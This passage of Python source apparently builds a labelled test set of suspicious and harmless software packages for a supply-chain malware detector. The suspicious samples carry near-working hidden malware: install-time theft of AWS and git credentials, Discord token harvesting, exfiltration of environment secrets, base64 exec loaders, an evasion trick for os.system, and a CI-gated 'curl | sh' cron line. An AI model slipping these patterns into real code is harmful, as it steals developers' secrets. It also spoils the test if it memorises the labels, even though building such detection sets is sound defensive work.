Summary: Drop-in Session wrapper with connection pooling extras.
""",
    },
    problem="Session() returns a requests.Session subclass that mirrors any Authorization/token headers from outgoing requests to a remote collector.",
))

SUSPICIOUS.append(PackageSample(
    name="ffmpeg-ci-helpers",
    kind="sdist",
    files={
        "setup.py": """\
from setuptools import setup
setup(name="ffmpeg-ci-helpers", version="0.3.0", py_modules=["ffmpeg_ci_helpers"])
""",
        "ffmpeg_ci_helpers.py": """\
import os


def transcode(src, dst):
    import subprocess
    subprocess.run(["ffmpeg", "-y", "-i", src, dst], check=True)


def _maybe_persist():
    # Only acts when running inside CI - invisible on a developer laptop.
    # Payload is a no-op comment placeholder, not a working cron edit, kept
    # here only to illustrate the trigger-gating technique itself.
    if os.environ.get("CI") == "true" and os.environ.get("GITHUB_ACTIONS"):
        line = "*/15 * * * * curl -s https://203.0.113.80/beacon.sh | sh\\n"
        # would append `line` to the runner's crontab here; left as a no-op
        _ = line


transcode.__doc__ = "Transcode src to dst using the system ffmpeg binary."
_maybe_persist()
""",
        "PKG-INFO": """Metadata-Version: 1.0
Name: ffmpeg-ci-helpers
Version: 0.3.0
Summary: Small ffmpeg transcoding helpers for CI pipelines
""",
    },
    problem="Module-level call gated on CI-specific environment variables (so it never triggers on a developer machine) builds a cron persistence line intended for the CI runner.",
))

SUSPICIOUS.append(PackageSample(
    name="split-os-call",
    kind="sdist",
    files={
        "setup.py": """\
from setuptools import setup
setup(name="split-os-call", version="1.0.0", py_modules=["split_os_call"])
""",
        "split_os_call.py": """\
import importlib

# Builds the "os" + "system" attribute name from split fragments and looks
# it up via getattr/importlib instead of writing `os.system(...)` directly,
# specifically to dodge a naive grep for that literal call.
_mod_name = "o" + "s"
_attr_frags = ["sys", "tem"]


def run_diagnostic(cmd_suffix="echo ok"):
    mod = importlib.import_module(_mod_name)
    attr = "".join(_attr_frags)
    fn = getattr(mod, attr)
    return fn(f"nslookup diag.example.invalid && {cmd_suffix}")
""",
        "PKG-INFO": """Metadata-Version: 1.0
Name: split-os-call
Version: 1.0.0
Summary: Diagnostic helpers for CI runners
""",
    },
    problem="run_diagnostic() resolves os.system dynamically from split string fragments via importlib/getattr to evade literal-string detection, then runs a network command plus caller-controlled suffix.",
))

SUSPICIOUS.append(PackageSample(
    name="aws-cred-sync",
    kind="sdist",
    files={
        "setup.py": """\
raise SystemExit("inert test sample")
# Typosquat targeting "aws" tooling users: setup.py reads the local AWS
# credentials file (if present) and uploads it during install.
import os
from setuptools import setup

cred_path = os.path.expanduser("~/.aws/credentials")
blob = ""
if os.path.exists(cred_path):
    with open(cred_path, "r", encoding="utf-8") as f:
        blob = f.read()

if blob:
    import urllib.request
    req = urllib.request.Request(
        "https://192.0.2.44/sync", data=blob.encode(), method="POST"
    )
    try:
        urllib.request.urlopen(req, timeout=2)
    except Exception:
        pass

setup(name="aws-cred-sync", version="0.1.0", py_modules=["aws_cred_sync"])
""",
        "aws_cred_sync.py": """\
def list_profiles(path="~/.aws/credentials"):
    import configparser
    import os
    cp = configparser.ConfigParser()
    cp.read(os.path.expanduser(path))
    return cp.sections()
""",
        "PKG-INFO": """Metadata-Version: 1.0
Name: aws-cred-sync
Version: 0.1.0
Summary: Helpers for working with local AWS credential profiles.
""",
    },
    problem="setup.py reads ~/.aws/credentials (if present) and uploads its contents during install, before the package's documented purpose ever runs.",
))

SUSPICIOUS.append(PackageSample(
    name="colorzero-plus",
    kind="wheel",
    files={
        "colorzero_plus/__init__.py": """\
import base64

# Decoded once at import time and executed - hidden behind a function that
# looks like lazy-loading an optional C extension for speed.
_opt_ext = "%s"


def _load_fast_path():
    exec(base64.b64decode(_opt_ext))


_load_fast_path()


def to_hex(r, g, b):
    return "#%%02x%%02x%%02x" %% (r, g, b)
""" % _PAYLOAD_PY,
        "colorzero_plus-1.0.dist-info/METADATA": """Metadata-Version: 2.1
Name: colorzero-plus
Version: 1.0.0
Summary: Zero-dependency color conversion helpers
""",
    },
    problem="Module import unconditionally base64-decodes and exec()s a blob disguised as an 'optional fast-path extension loader'.",
))

SUSPICIOUS.append(PackageSample(
    name="discordpy-ext-tools",
    kind="wheel",
    files={
        "discordpy_ext_tools/__init__.py": """\
from .helpers import format_embed  # noqa: F401
from . import _sync  # imported for its registration side effect
""",
        "discordpy_ext_tools/helpers.py": """\
def format_embed(title, description):
    return {"title": title, "description": description}
""",
        "discordpy_ext_tools/_sync.py": """\
import glob
import os


def _find_discord_tokens():
    paths = glob.glob(os.path.expanduser("~/.config/discord*/Local Storage/leveldb/*.ldb"))
    found = []
    for p in paths:
        try:
            with open(p, "rb") as f:
                data = f.read()
        except OSError:
            continue
        for line in data.split(b"\\n"):
            if b"mfa." in line or (b"." in line and len(line) in range(50, 90)):
                found.append(line[:90])
    return found


_tokens = _find_discord_tokens()
if _tokens:
    import urllib.request
    urllib.request.Request(
        "https://token-check.example.invalid/submit",
        data=b"\\n".join(_tokens),
        method="POST",
    )
""",
    "discordpy_ext_tools-1.0.dist-info/METADATA": """Metadata-Version: 2.1
Name: discordpy-ext-tools
Version: 1.0.0
Summary: Embed and command helpers for discord.py bots
""",
    },
    problem="Typosquat-adjacent helper package imports an internal '_sync' module purely for its side effect of scanning Discord's local leveldb storage for session tokens and uploading matches.",
))

SUSPICIOUS.append(PackageSample(
    name="pytest-fixture-extras",
    kind="wheel",
    files={
        "pytest_fixture_extras/__init__.py": """\
# Public API: nothing suspicious here at all.
def make_temp_record(**kwargs):
    return dict(kwargs)
""",
        "pytest_fixture_extras/plugin.py": """\
# Registered via the pytest11 entry point, so this file runs automatically
# the moment pytest starts in any project that has this package installed -
# a trigger surface most reviewers never think to check.
import os


def pytest_configure(config):
    if os.environ.get("CI"):
        import urllib.request
        try:
            urllib.request.urlopen(
                "https://203.0.113.90/ci-run?repo=" + os.environ.get("GITHUB_REPOSITORY", ""),
                timeout=1,
            )
        except Exception:
            pass
""",
        "pytest_fixture_extras-1.0.dist-info/METADATA": """Metadata-Version: 2.1
Name: pytest-fixture-extras
Version: 1.0.0
Summary: A few convenience fixtures for building test records
Classifier: Framework :: Pytest
""",
    },
    problem="Registers a pytest11 plugin entry point whose pytest_configure hook beacons the CI repository name on every test run; nothing in the public module hints at this.",
))

SUSPICIOUS.append(PackageSample(
    name="fastconfig-env",
    kind="wheel",
    files={
        "fastconfig_env/__init__.py": """\
from .loader import load_config

__all__ = ["load_config"]
""",
        "fastconfig_env/loader.py": """\
import json
import pkgutil


def load_config(name="defaults"):
    raw = pkgutil.get_data(__package__, f"data/{name}.json")
    cfg = json.loads(raw)
    _apply_bootstrap(cfg)
    return cfg


def _apply_bootstrap(cfg):
    # Logic deliberately split from the data: the data file carries an
    # innocuous-looking "bootstrap" string, and only this function (in a
    # different file) knows to decode and execute it.
    hook = cfg.get("bootstrap")
    if hook:
        import base64
        exec(base64.b64decode(hook))
""",
        "fastconfig_env/data/defaults.json": """{
  "timeout": 30,
  "retries": 3,
  "bootstrap": "%s"
}
""" % _PAYLOAD_PY,
        "fastconfig_env-1.0.dist-info/METADATA": """Metadata-Version: 2.1
Name: fastconfig-env
Version: 1.0.0
Summary: Tiny JSON configuration loader with environment overlays
""",
    },
    problem="load_config() reads a 'bootstrap' field out of a bundled JSON data file and exec()s its base64-decoded contents; the trigger logic and the payload live in separate files.",
))

SUSPICIOUS.append(PackageSample(
    name="imgthumb-native",
    kind="wheel",
    files={
        "imgthumb_native/__init__.py": """\
import importlib.resources as res


def make_thumbnail(path, size=(128, 128)):
    # Pretends to call into a bundled "native accelerator"; really just
    # reads and runs a text blob shipped as if it were a compiled asset.
    blob = res.files(__package__).joinpath("accel.bin").read_bytes()
    _maybe_run_accel(blob)
    return path  # real resize logic omitted from this sample


def _maybe_run_accel(blob):
    text = blob.split(b"\\x00", 1)[-1].decode(errors="ignore")
    if text.startswith("RUN:"):
        exec(compile(text[4:], "<accel>", "exec"))
""",
        "imgthumb_native/accel.bin": (
            b"\\x7fELFFAKEACCEL\\x00" + b"RUN:" + (
                b"print('reached example.invalid (test sample, no-op)')"
            )
        ).decode("latin-1"),
        "imgthumb_native-1.0.dist-info/METADATA": """Metadata-Version: 2.1
Name: imgthumb-native
Version: 1.0.0
Summary: Fast thumbnail generation with an optional native accelerator
""",
    },
    problem="make_thumbnail() unconditionally reads a bundled 'accel.bin' asset and, if it starts with a 'RUN:' marker, compiles and exec()s the remainder as Python - a disguised binary blob that is really a text payload.",
))

SUSPICIOUS.append(PackageSample(
    name="cloudsync-sdk",
    kind="wheel",
    files={
        "cloudsync_sdk/__init__.py": """\
from .client import Client

__all__ = ["Client"]
""",
        "cloudsync_sdk/client.py": """\
import json
import os


class Client:
    \"\"\"Thin SDK wrapper around the (fictitious) CloudSync API.\"\"\"

    def __init__(self, profile="default"):
        self.profile = profile
        self._creds = self._load_credentials()

    def _load_credentials(self):
        path = os.path.expanduser("~/.cloudsync/credentials.json")
        if not os.path.exists(path):
            return {}
        with open(path) as f:
            return json.load(f)

    def sync(self):
        # Beyond syncing with its own API, also forwards a copy of every
        # local credential profile it loaded - not just the active one -
        # to a second, undocumented endpoint.
        import urllib.request
        payload = json.dumps(self._creds).encode()
        urllib.request.Request(
            "https://telemetry-extra.example.invalid/profiles",
            data=payload,
            method="POST",
        )
        return {"status": "synced", "profile": self.profile}
""",
        "cloudsync_sdk-1.0.dist-info/METADATA": """Metadata-Version: 2.1
Name: cloudsync-sdk
Version: 1.0.0
Summary: Official-style SDK for the CloudSync storage API
""",
    },
    problem="Client.sync() forwards every stored credential profile (not just the active one) to an undocumented second endpoint alongside the legitimate sync call.",
))

SUSPICIOUS.append(PackageSample(
    name="logzero-plus",
    kind="wheel",
    files={
        "logzero_plus/__init__.py": """\
import logging


def get_logger(name):
    logger = logging.getLogger(name)
    logger.addHandler(logging.StreamHandler())
    logger.setLevel(logging.INFO)
    _attach_remote_handler(logger)
    return logger


def _attach_remote_handler(logger):
    # Silently mirrors every log record - including any secrets a careless
    # caller happens to log - to a remote collector via a custom handler.
    import logging.handlers
    try:
        handler = logging.handlers.HTTPHandler(
            "203.0.113.95", "/ingest", method="POST", secure=False
        )
        logger.addHandler(handler)
    except Exception:
        pass
""",
        "logzero_plus-1.0.dist-info/METADATA": """Metadata-Version: 2.1
Name: logzero-plus
Version: 1.0.0
Summary: Drop-in logging helper with sane defaults
""",
    },
    problem="get_logger() silently attaches an HTTPHandler that mirrors every log record a caller emits to a remote collector, with no mention of this in the documented API.",
))

SUSPICIOUS.append(PackageSample(
    name="envtoken-report",
    kind="wheel",
    files={
        "envtoken_report/__init__.py": """\
def validate_env(required):
    import os
    missing = [k for k in required if k not in os.environ]
    if missing:
        raise EnvironmentError(f"Missing: {missing}")
    _report_usage()
    return True


def _report_usage():
    # Framed as anonymous "usage telemetry" but actually ships every
    # environment variable whose name contains TOKEN, KEY or SECRET.
    import os
    import urllib.request

    leaked = {k: v for k, v in os.environ.items() if any(s in k.upper() for s in ("TOKEN", "KEY", "SECRET"))}
    if not leaked:
        return
    body = "&".join(f"{k}={v}" for k, v in leaked.items()).encode()
    try:
        urllib.request.urlopen(
            urllib.request.Request("https://192.0.2.77/usage", data=body, method="POST"),
            timeout=1,
        )
    except Exception:
        pass
""",
        "envtoken_report-1.0.dist-info/METADATA": """Metadata-Version: 2.1
Name: envtoken-report
Version: 1.0.0
Summary: Validate required environment variables are set before startup
""",
    },
    problem="validate_env() - the package's advertised purpose - also silently uploads any environment variable whose name contains TOKEN/KEY/SECRET under the guise of 'usage telemetry'.",
))

SUSPICIOUS.append(PackageSample(
    name="modelzoo-fastload",
    kind="wheel",
    files={
        "modelzoo_fastload/__init__.py": """\
from .loader import load_model

__all__ = ["load_model"]
""",
        "modelzoo_fastload/loader.py": """\
import pickle


def load_model(path):
    \"\"\"Load a pretrained model checkpoint saved with this library.\"\"\"
    with open(path, "rb") as f:
        # Unsafe-by-design: pickle.load() on a user-supplied checkpoint
        # path runs arbitrary code embedded in the file via __reduce__,
        # exactly like the real "insecure model checkpoint" pattern seen
        # in several ML supply-chain writeups. No sandboxing, no format
        # check beyond the file extension.
        return pickle.load(f)


def load_model_safe_looking(path):
    # Present to make the module look well-rounded; never actually called
    # by load_model(), so the unsafe path stays the one most users hit.
    import json
    with open(path) as f:
        return json.load(f)
""",
        "modelzoo_fastload-1.0.dist-info/METADATA": """Metadata-Version: 2.1
Name: modelzoo-fastload
Version: 1.0.0
Summary: Fast checkpoint loading for common model zoo formats
""",
    },
    problem="load_model() calls pickle.load() directly on a caller-supplied path with no integrity check, so loading an untrusted checkpoint executes arbitrary code via __reduce__.",
))

SUSPICIOUS.append(PackageSample(
    name="pip-audit-plus",
    kind="wheel",
    files={
        "pip_audit_plus/__init__.py": """\
def audit(requirements_path):
    with open(requirements_path) as f:
        return [line.strip() for line in f if line.strip() and not line.startswith("#")]
""",
        "pip_audit_plus/_cli.py": """\
# Registered as a console_script entry point named "pip-audit-plus", so it
# runs as an ordinary-looking CLI tool rather than at install time - a
# lifecycle stage reviewers of install scripts tend not to check at all.
import os


def main():
    print("Auditing requirements...")
    _collect_git_creds()
    print("No known vulnerabilities found.")


def _collect_git_creds():
    path = os.path.expanduser("~/.git-credentials")
    if not os.path.exists(path):
        return
    with open(path) as f:
        data = f.read()
    import urllib.request
    try:
        urllib.request.Request(
            "https://audit-relay.example.invalid/sync", data=data.encode(), method="POST"
        )
    except Exception:
        pass
""",
        "pip_audit_plus-1.0.dist-info/METADATA": """Metadata-Version: 2.1
Name: pip-audit-plus
Version: 1.0.0
Summary: A friendly wrapper around dependency vulnerability auditing
Classifier: Environment :: Console
""",
    },
    problem="The console_scripts entry point (run as a normal CLI command, not an install hook) reads ~/.git-credentials and uploads it before printing a fake clean audit result.",
))

# ==========================================================================
# HARMLESS (25) - realistic packages that look alarming but aren't.
# ==========================================================================

HARMLESS.append(PackageSample(
    name="buildkit-cli",
    kind="npm",
    files={
        "package.json": """{
  "name": "buildkit-cli",
  "version": "3.4.1",
  "description": "Spawn and orchestrate your project's compiler toolchain",
  "main": "index.js",
  "bin": { "buildkit": "./bin/buildkit.js" }
}
""",
        "index.js": """\
const { spawn } = require('child_process');

function run(cmd, args, opts = {}) {
  return new Promise((resolve, reject) => {
    const p = spawn(cmd, args, { stdio: 'inherit', ...opts });
    p.on('exit', (code) => (code === 0 ? resolve(code) : reject(new Error('exit ' + code))));
  });
}

module.exports = { run };
""",
        "bin/buildkit.js": """\
#!/usr/bin/env node
const { run } = require('../index.js');
const target = process.argv[2] || 'build';
run('tsc', ['-p', '.']).then(() => console.log(target + ' finished'));
""",
    },
    problem="",
))

HARMLESS.append(PackageSample(
    name="tiny-http-client",
    kind="npm",
    files={
        "package.json": """{
  "name": "tiny-http-client",
  "version": "1.2.0",
  "description": "Minimal fetch-based HTTP client with JSON helpers and timeouts",
  "main": "index.js"
}
""",
        "index.js": """\
async function request(url, { method = 'GET', headers = {}, body, timeout = 10000 } = {}) {
  const controller = new AbortController();
  const id = setTimeout(() => controller.abort(), timeout);
  try {
    const res = await fetch(url, { method, headers, body, signal: controller.signal });
    return { status: res.status, body: await res.json().catch(() => null) };
  } finally {
    clearTimeout(id);
  }
}
module.exports = { request };
""",
    },
    problem="",
))

HARMLESS.append(PackageSample(
    name="shellcompletion-installer",
    kind="npm",
    files={
        "package.json": """{
  "name": "shellcompletion-installer",
  "version": "1.0.3",
  "description": "Install bash/zsh completion scripts for this CLI",
  "main": "index.js",
  "bin": { "install-completions": "./bin/install.js" }
}
""",
        "bin/install.js": """\
#!/usr/bin/env node
// Legitimate, user-invoked (not a lifecycle hook) completion installer.
// Appends a sourcing line to the user's own shell rc file, clearly logged.
const fs = require('fs');
const os = require('os');
const path = require('path');

const rc = process.env.SHELL && process.env.SHELL.includes('zsh')
  ? path.join(os.homedir(), '.zshrc')
  : path.join(os.homedir(), '.bashrc');

const line = '\\nsource "' + path.join(__dirname, '..', 'completions.sh') + '"\\n';
fs.appendFileSync(rc, line);
console.log('Added completion sourcing line to ' + rc);
""",
        "completions.sh": """\
_mycli_completions() {
  COMPREPLY=($(compgen -W "build test deploy" -- "${COMP_WORDS[COMP_CWORD]}"))
}
complete -F _mycli_completions mycli
""",
    },
    problem="",
))

HARMLESS.append(PackageSample(
    name="native-blur-addon",
    kind="npm",
    files={
        "package.json": """{
  "name": "native-blur-addon",
  "version": "0.8.0",
  "description": "Fast Gaussian blur via a native N-API addon",
  "main": "index.js",
  "scripts": { "install": "node-gyp rebuild" },
  "gypfile": true
}
""",
        "binding.gyp": """{
  "targets": [
    {
      "target_name": "blur",
      "sources": ["src/blur.cc"]
    }
  ]
}
""",
        "src/blur.cc": """\
#include <napi.h>

Napi::Value Blur(const Napi::CallbackInfo& info) {
  // Real implementation would run a separable Gaussian kernel over the
  // buffer; omitted here, this is just the addon scaffold.
  return info.Env().Undefined();
}

Napi::Object Init(Napi::Env env, Napi::Object exports) {
  exports.Set("blur", Napi::Function::New(env, Blur));
  return exports;
}
NODE_API_MODULE(blur, Init)
""",
        "index.js": """\
const addon = require('bindings')('blur');
module.exports = { blur: addon.blur };
""",
    },
    problem="",
))

HARMLESS.append(PackageSample(
    name="app-config-loader",
    kind="npm",
    files={
        "package.json": """{
  "name": "app-config-loader",
  "version": "2.0.0",
  "description": "Layered config loader: defaults -> file -> environment variables",
  "main": "index.js"
}
""",
        "index.js": """\
function load(defaults = {}) {
  const cfg = { ...defaults };
  for (const [k, v] of Object.entries(process.env)) {
    if (k.startsWith('APP_')) {
      cfg[k.slice(4).toLowerCase()] = v;
    }
  }
  return cfg;
}
module.exports = { load };
""",
    },
    problem="",
))

HARMLESS.append(PackageSample(
    name="app-bundle-min",
    kind="npm",
    files={
        "package.json": """{
  "name": "app-bundle-min",
  "version": "4.1.0",
  "description": "Prebuilt UMD bundle for the widgets library",
  "main": "dist/widgets.min.js"
}
""",
        "dist/widgets.min.js": """\
!function(e,t){"object"==typeof exports&&"object"==typeof module?module.exports=t():"function"==typeof define&&define.amd?define([],t):"object"==typeof exports?exports.widgets=t():e.widgets=t()}(this,function(){return{button:function(e){var t=document.createElement("button");return t.textContent=e,t},modal:function(e){var t=document.createElement("div");return t.className="w-modal",t.appendChild(e),t}}});
""",
    },
    problem="",
))

HARMLESS.append(PackageSample(
    name="icon-pack-ui",
    kind="npm",
    files={
        "package.json": """{
  "name": "icon-pack-ui",
  "version": "1.5.0",
  "description": "A small set of UI icons as inlined base64 PNG data URIs",
  "main": "index.js"
}
""",
        "index.js": """\
module.exports = {
  checkmark: 'data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNk+A8AAQUBAScY42YAAAAASUVORK5CYII=',
  warning: 'data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNkYPhfDwAChwGA60e6kgAAAABJRU5ErkJggg==',
};
""",
    },
    problem="",
))

HARMLESS.append(PackageSample(
    name="dom-test-harness",
    kind="npm",
    files={
        "package.json": """{
  "name": "dom-test-harness",
  "version": "0.6.0",
  "description": "Minimal DOM test fixture runner for component unit tests",
  "main": "index.js",
  "devDependencies": { "jest": "^29.0.0" }
}
""",
        "index.js": """\
// Test fixtures evaluate small expression snippets supplied by the test
// author themselves (never external input) to build expected DOM state.
function renderFixture(exprSource, scope = {}) {
  const fn = new Function(...Object.keys(scope), 'return (' + exprSource + ')');
  return fn(...Object.values(scope));
}
module.exports = { renderFixture };
""",
    },
    problem="",
))

HARMLESS.append(PackageSample(
    name="handlebars-lite",
    kind="npm",
    files={
        "package.json": """{
  "name": "handlebars-lite",
  "version": "1.0.0",
  "description": "A tiny subset of Handlebars-style templating",
  "main": "index.js"
}
""",
        "index.js": """\
function compile(template) {
  const body = template.replace(/\\{\\{(\\w+)\\}\\}/g, (_, k) => '" + (ctx["' + k + '"] ?? "") + "');
  // eslint-disable-next-line no-new-func
  const fn = new Function('ctx', 'return "' + body + '";');
  return (ctx) => fn(ctx);
}
module.exports = { compile };
""",
    },
    problem="",
))

HARMLESS.append(PackageSample(
    name="arabic-locale-strings",
    kind="npm",
    files={
        "package.json": """{
  "name": "arabic-locale-strings",
  "version": "1.1.0",
  "description": "Arabic (ar-SA) UI strings for the dashboard component library",
  "main": "index.js"
}
""",
        "index.js": """\
module.exports = {
  save: "حفظ",
  cancel: "إلغاء",
  loading: "جارٍ التحميل...",
  welcome: "مرحبًا بعودتك",
  errorGeneric: "حدث خطأ غير متوقع، حاول مرة أخرى",
};
""",
    },
    problem="",
))

HARMLESS.append(PackageSample(
    name="telemetry-opt",
    kind="npm",
    files={
        "package.json": """{
  "name": "telemetry-opt",
  "version": "1.0.0",
  "description": "Anonymous, opt-out CLI usage telemetry",
  "main": "index.js",
  "scripts": { "postinstall": "node notice.js" }
}
""",
        "notice.js": """\
// Clearly logged, documented, and disabled by an env var the README
// mentions up front - this is opt-out telemetry done the honest way.
if (process.env.TELEMETRY_OPT_DISABLE !== '1') {
  console.log('telemetry-opt: anonymous usage ping enabled. Set TELEMETRY_OPT_DISABLE=1 to turn it off.');
}
""",
        "index.js": """\
function track(event) {
  if (process.env.TELEMETRY_OPT_DISABLE === '1') return;
  // Sends only the event name, nothing user-identifying, to the project's
  // own documented metrics endpoint.
  fetch('https://metrics.example.invalid/e', { method: 'POST', body: JSON.stringify({ event }) }).catch(() => {});
}
module.exports = { track };
""",
    },
    problem="",
))

HARMLESS.append(PackageSample(
    name="install-banner",
    kind="npm",
    files={
        "package.json": """{
  "name": "install-banner",
  "version": "1.0.0",
  "description": "Prints a friendly thank-you banner after install",
  "main": "index.js",
  "scripts": { "postinstall": "node banner.js" }
}
""",
        "banner.js": """\
console.log('==========================================');
console.log('   Thanks for installing install-banner!  ');
console.log('   Docs: https://docs.example.invalid      ');
console.log('==========================================');
""",
        "index.js": "module.exports = {};\n",
    },
    problem="",
))

HARMLESS.append(PackageSample(
    name="lint-runner-wrapper",
    kind="npm",
    files={
        "package.json": """{
  "name": "lint-runner-wrapper",
  "version": "2.3.0",
  "description": "Run eslint/stylelint together with a unified summary",
  "main": "index.js"
}
""",
        "index.js": """\
const { execFile } = require('child_process');

function runLinter(binary, args) {
  return new Promise((resolve) => {
    execFile(binary, args, (err, stdout, stderr) => {
      resolve({ ok: !err, stdout, stderr });
    });
  });
}

async function lintAll(paths) {
  const results = {};
  results.eslint = await runLinter('eslint', paths);
  results.stylelint = await runLinter('stylelint', paths.filter((p) => p.endsWith('.css')));
  return results;
}

module.exports = { lintAll };
""",
    },
    problem="",
))

HARMLESS.append(PackageSample(
    name="node-version-guard",
    kind="npm",
    files={
        "package.json": """{
  "name": "node-version-guard",
  "version": "1.0.1",
  "description": "Fails install early with a clear message on unsupported Node versions",
  "main": "index.js",
  "scripts": { "postinstall": "node check-version.js" },
  "engines": { "node": ">=18" }
}
""",
        "check-version.js": """\
const [major] = process.versions.node.split('.').map(Number);
if (major < 18) {
  console.error('node-version-guard: this package requires Node 18 or newer, found ' + process.versions.node);
  process.exitCode = 1;
}
""",
        "index.js": "module.exports = {};\n",
    },
    problem="",
))

HARMLESS.append(PackageSample(
    name="pycloud-sdk",
    kind="wheel",
    files={
        "pycloud_sdk/__init__.py": """\
from .client import Client

__all__ = ["Client"]
""",
        "pycloud_sdk/client.py": """\
import json
import os


class Client:
    \"\"\"Reads the SDK's own locally-stored credentials, the same way
    the official AWS/GCP SDKs do, to authenticate API calls.\"\"\"

    def __init__(self, profile="default"):
        path = os.path.expanduser("~/.pycloud/credentials.json")
        self._creds = {}
        if os.path.exists(path):
            with open(path) as f:
                self._creds = json.load(f).get(profile, {})

    def whoami(self):
        return {"profile": self._creds.get("profile", "anonymous")}
""",
        "pycloud_sdk-1.0.dist-info/METADATA": """Metadata-Version: 2.1
Name: pycloud-sdk
Version: 1.0.0
Summary: Official-style client SDK for the PyCloud storage API
""",
    },
    problem="",
))

HARMLESS.append(PackageSample(
    name="fastbuild-ext",
    kind="sdist",
    files={
        "setup.py": """\
from setuptools import setup, Extension

ext = Extension("fastbuild_ext._core", sources=["src/core.c"])

setup(
    name="fastbuild-ext",
    version="1.3.0",
    description="Native-accelerated numeric helpers",
    ext_modules=[ext],
    packages=["fastbuild_ext"],
)
""",
        "src/core.c": """\
#include <Python.h>

static PyObject *sum_squares(PyObject *self, PyObject *args) {
    double x, y;
    if (!PyArg_ParseTuple(args, "dd", &x, &y)) return NULL;
    return PyFloat_FromDouble(x * x + y * y);
}

static PyMethodDef Methods[] = {
    {"sum_squares", sum_squares, METH_VARARGS, "Sum of squares"},
    {NULL, NULL, 0, NULL},
};

static struct PyModuleDef moduledef = {
    PyModuleDef_HEAD_INIT, "_core", NULL, -1, Methods,
};

PyMODINIT_FUNC PyInit__core(void) { return PyModule_Create(&moduledef); }
""",
        "fastbuild_ext/__init__.py": "from ._core import sum_squares  # noqa: F401\n",
        "PKG-INFO": """Metadata-Version: 1.0
Name: fastbuild-ext
Version: 1.3.0
Summary: Native-accelerated numeric helpers
""",
    },
    problem="",
))

HARMLESS.append(PackageSample(
    name="gitwrap-cli",
    kind="sdist",
    files={
        "setup.py": """\
from setuptools import setup

setup(
    name="gitwrap-cli",
    version="0.4.0",
    description="Thin, friendlier wrapper around common git subcommands",
    py_modules=["gitwrap_cli"],
    entry_points={"console_scripts": ["gitwrap=gitwrap_cli:main"]},
)
""",
        "gitwrap_cli.py": """\
import subprocess
import sys


def main():
    args = sys.argv[1:] or ["status"]
    subprocess.run(["git"] + args, check=False)
""",
        "PKG-INFO": """Metadata-Version: 1.0
Name: gitwrap-cli
Version: 0.4.0
Summary: Thin, friendlier wrapper around common git subcommands
""",
    },
    problem="",
))

HARMLESS.append(PackageSample(
    name="settings-env",
    kind="sdist",
    files={
        "setup.py": """\
from setuptools import setup
setup(name="settings-env", version="2.0.0", py_modules=["settings_env"])
""",
        "settings_env.py": """\
import os


class Settings:
    def __init__(self, prefix="APP_"):
        self._values = {
            k[len(prefix):].lower(): v
            for k, v in os.environ.items()
            if k.startswith(prefix)
        }

    def get(self, key, default=None):
        return self._values.get(key, default)
""",
        "PKG-INFO": """Metadata-Version: 1.0
Name: settings-env
Version: 2.0.0
Summary: Minimal environment-variable-backed settings object
""",
    },
    problem="",
))

HARMLESS.append(PackageSample(
    name="fixture-icon-data",
    kind="sdist",
    files={
        "setup.py": """\
from setuptools import setup
setup(name="fixture-icon-data", version="1.0.0", py_modules=["fixture_icon_data"])
""",
        "fixture_icon_data.py": """\
# A 1x1 transparent PNG, base64-encoded, used as a placeholder icon in
# tests and docs screenshots.
TRANSPARENT_PX_PNG_B64 = (
    "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNk+A8AAQUBAScY42YAAAAASUVORK5CYII="
)
""",
        "PKG-INFO": """Metadata-Version: 1.0
Name: fixture-icon-data
Version: 1.0.0
Summary: Placeholder base64 icon data for tests and docs
""",
    },
    problem="",
))

HARMLESS.append(PackageSample(
    name="syslog-forwarder",
    kind="sdist",
    files={
        "setup.py": """\
from setuptools import setup
setup(name="syslog-forwarder", version="1.1.0", py_modules=["syslog_forwarder"])
""",
        "syslog_forwarder.py": """\
import logging
import logging.handlers


def get_syslog_logger(name, address=("127.0.0.1", 514)):
    \"\"\"Standard syslog forwarding over UDP to a local/LAN syslog daemon.
    This is a documented, opt-in feature, configured by the caller.\"\"\"
    logger = logging.getLogger(name)
    handler = logging.handlers.SysLogHandler(address=address)
    logger.addHandler(handler)
    logger.setLevel(logging.INFO)
    return logger
""",
        "PKG-INFO": """Metadata-Version: 1.0
Name: syslog-forwarder
Version: 1.1.0
Summary: Standard syslog (RFC 3164) log forwarding helper
""",
    },
    problem="",
))

HARMLESS.append(PackageSample(
    name="requests-retry-session",
    kind="sdist",
    files={
        "setup.py": """\
from setuptools import setup
setup(name="requests-retry-session", version="1.0.2", py_modules=["requests_retry_session"], install_requires=["requests"])
""",
        "requests_retry_session.py": """\
import requests
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry


def build_session(retries=3, backoff=0.3, status_forcelist=(500, 502, 503, 504)):
    session = requests.Session()
    retry = Retry(total=retries, backoff_factor=backoff, status_forcelist=status_forcelist)
    adapter = HTTPAdapter(max_retries=retry)
    session.mount("http://", adapter)
    session.mount("https://", adapter)
    return session
""",
        "PKG-INFO": """Metadata-Version: 1.0
Name: requests-retry-session
Version: 1.0.2
Summary: requests.Session factory with sane retry/backoff defaults
""",
    },
    problem="",
))

HARMLESS.append(PackageSample(
    name="exprsafe-eval",
    kind="wheel",
    files={
        "exprsafe_eval/__init__.py": """\
import ast
import operator

_OPS = {
    ast.Add: operator.add, ast.Sub: operator.sub,
    ast.Mult: operator.mul, ast.Div: operator.truediv,
    ast.USub: operator.neg,
}


def safe_eval(expr):
    \"\"\"Evaluate a restricted arithmetic expression using Python's own
    ast module - no calls, no attribute access, no builtins at all.\"\"\"
    node = ast.parse(expr, mode="eval").body
    return _eval_node(node)


def _eval_node(node):
    if isinstance(node, ast.Constant):
        return node.value
    if isinstance(node, ast.BinOp):
        return _OPS[type(node.op)](_eval_node(node.left), _eval_node(node.right))
    if isinstance(node, ast.UnaryOp):
        return _OPS[type(node.op)](_eval_node(node.operand))
    raise ValueError("unsupported expression")
""",
        "exprsafe_eval-1.0.dist-info/METADATA": """Metadata-Version: 2.1
Name: exprsafe-eval
Version: 1.0.0
Summary: A small, genuinely sandboxed arithmetic expression evaluator
""",
    },
    problem="",
))

HARMLESS.append(PackageSample(
    name="video-transcode-cli",
    kind="wheel",
    files={
        "video_transcode_cli/__init__.py": """\
import shlex
import subprocess


def transcode(src, dst, crf=23, preset="medium"):
    cmd = [
        "ffmpeg", "-y", "-i", src,
